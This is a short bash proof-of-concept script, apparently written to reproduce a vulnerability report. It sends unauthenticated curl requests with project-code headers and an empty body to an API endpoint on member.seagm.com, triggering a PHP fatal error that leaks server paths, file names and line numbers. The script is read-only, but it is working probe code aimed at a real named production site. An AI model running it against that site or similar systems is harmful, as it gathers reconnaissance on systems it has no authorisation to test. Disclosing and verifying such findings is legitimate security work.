#!/usr/bin/env bash
# member.seagm.com /api/check-user-account-verified 未认证 PHP fatal → 绝对路径/文件/行号泄露
# 只读、单发；请保持 --noproxy '*'（有系统代理会拿到假响应）

H='https://member.seagm.com'
U="$H/api/check-user-account-verified"
P='seagm'   # 项目/店铺码，公开值即可，不是凭据
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

echo '=== [0] 阴性基线：不带项目头 ==='
curl -sS --noproxy '*' -A "$UA" -D - -X POST "$U" -H 'Content-Length: 0'
echo; echo

echo '=== [1] 命中：带项目头 + 空 body ==='
curl -sS --noproxy '*' -A "$UA" -D - -X POST "$U" \
  -H "Project-Code: $P" -H "X-Project-Code: $P" -H "M-Store: $P" \
  -H 'Content-Length: 0'
echo; echo

echo '=== [2] 对照：另一 /api 端点（应为统一鉴权错误） ==='
curl -sS --noproxy '*' -A "$UA" -D - "$H/api/get-user-info"
echo

# 判据：步骤 1 的 body 同时含
#   "Too few arguments to function _get()"  -> 未捕获 fatal
#   "/var/www/<site>/..."                  -> 部署绝对路径
#   "on line N"                            -> 内部文件行号
# 命中则成立；结合步骤 0 的 403302 "Project Code is required." 说明项目头只是分支前置、非鉴权。
